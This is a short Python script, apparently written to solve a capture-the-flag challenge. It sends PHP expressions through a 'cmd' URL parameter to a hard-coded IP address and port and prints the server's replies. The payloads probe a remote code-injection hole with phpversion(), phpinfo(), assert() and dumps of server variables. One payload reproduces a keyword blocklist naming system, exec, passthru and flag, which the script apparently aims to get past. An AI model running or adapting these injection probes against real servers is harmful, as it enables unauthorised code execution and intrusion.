import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def body(v):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")   # %3F etc, PHP decodes back
    try:
        r=urllib.request.urlopen(url, timeout=20)
        return r.read()
    except Exception as e:
        return b"ERR "+str(e).encode()

tests=[
 ("phpversion()",          "phpversion()"),
 ("print phpversion()",    "print phpversion()"),
 ("var_dump PHP_VERSION",  "var_dump(PHP_VERSION)"),
 ("var_dump autoload",     "var_dump(spl_autoload_functions())"),
 ("var_dump re2_loaded",   "var_dump(extension_loaded('re2'))"),
 ("var_dump regex",        "var_dump('/\?|>/i')"),
 ("var_dump filter1",      "var_dump(preg_match('/system|exec|highlight|show_source|include|passthru|php|flag|print_r|cat|head|tail|more|less|;/i','a'))"),
 ("var_dump qs",           "var_dump($_SERVER['QUERY_STRING'])"),
 ("assert mdx",            "assert('print(123456789)')"),
 ("phpinfo()",             "phpinfo()"),
]
for name,v in tests:
    b=body(v)
    tail=b.split(b"?>")[-1]
    print(f"[{name}] len={len(b)} tail={tail[:200]!r}")
